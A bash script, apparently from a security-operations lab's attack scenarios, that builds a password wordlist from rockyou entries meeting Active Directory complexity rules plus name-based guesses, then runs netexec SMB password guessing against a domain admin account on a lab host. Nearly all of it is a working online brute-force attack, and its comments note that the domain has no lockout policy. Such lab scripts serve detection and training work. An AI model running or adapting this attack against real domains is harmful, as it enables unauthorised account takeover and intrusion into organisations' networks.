#!/bin/bash
# Phase 4 step 6 — online password guessing against the Domain Admin found by BloodHound
#   T1110.001 Brute Force: Password Guessing, T1078.002 Valid Accounts: Domain Accounts
# No lockout in this domain, so one account can be guessed for as long as the attacker wants.
# Wordlist = rockyou entries that pass AD complexity (>= 7 chars, 3 of 4 classes) + name-based guesses.
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/06-target-domain-admin.sh
set -u
cd /home/kali
python3 - <<'PY'
import re
out = []
for w in open('/usr/share/wordlists/rockyou.txt', encoding='latin-1'):
    w = w.rstrip('\n')
    if len(w) >= 7 and sum(bool(re.search(p, w)) for p in ('[a-z]', '[A-Z]', '[0-9]', '[^A-Za-z0-9]')) >= 3:
        out.append(w)
    if len(out) >= 3000:
        break
base = ['Helpdesk', 'HelpDesk', 'Support', 'Admin', 'Soclab', 'Welcome', 'Password', 'P@ssw0rd', 'Winter', 'Summer']
extra = [f'{b}{s}' for b in base for s in ('1!', '123!', '2025!', '2026!', '@123', '#1')]
open('da-guess.txt', 'w').write('\n'.join(extra + out) + '\n')
print('wordlist:', len(extra + out))
PY
echo "== start $(date -u +%FT%TZ)"
netexec smb 10.10.10.10 -u it.helpdesk -p da-guess.txt </dev/null 2>/dev/null | grep -F '[+]' \
  | sed -E 's/:(..)[^: ]*( *\(Pwn3d!\))?( *)$/:\1******\2/' | tee da.found
echo "== end $(date -u +%FT%TZ)"
